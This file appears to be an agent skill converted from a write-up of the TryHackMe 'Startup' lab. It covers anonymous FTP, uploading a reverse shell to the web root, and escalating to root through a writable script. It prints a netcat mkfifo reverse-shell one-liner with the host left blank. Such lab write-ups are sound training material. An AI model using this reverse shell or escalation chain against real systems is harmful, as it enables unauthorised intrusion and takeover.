---
id: challenge-startup-a556b6
name: Startup
description: write-up for Tryhackme room Startup Difficulty level - Easy Start with Nmap scan Result show Anonymous FTP login possible we log in to FTP, download available files and go through all directories Now go to web page, its look empty so run gobuster on it when we go through the "/files" we can notice the same documents which we found in FTP login, so if we can upload a Reverse Shell to using FTP login we can get shell Upload your prefer reverse shell code, you can find some reverse shell here Upload reverse shell into "ftp" folder then navigate into location in browser and execute the code. Succe
category: web
triggers: [startup, general, unknown]
tools: [nmap, gobuster, netcat, python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: munazzir-tryhackme-writeup-ad0fdfcf8729
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Startup

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `munazzir-tryhackme-writeup-ad0fdfcf8729.json` (`TECH-69DF5BF7B9CA124F`)
**Source validation:** `imported`

## When to use

- Startup
- general
- Unknown

## Steps

### 1. Privilege Escalation

There is script which is owned by root when execute it will echo which written in "/etc/print.sh" this file owed by lennie we can write the file so we can edit and another shell inside it. after adding this to file, execute or wait some time. Finally root.

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc  9999 >/tmp/f/
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
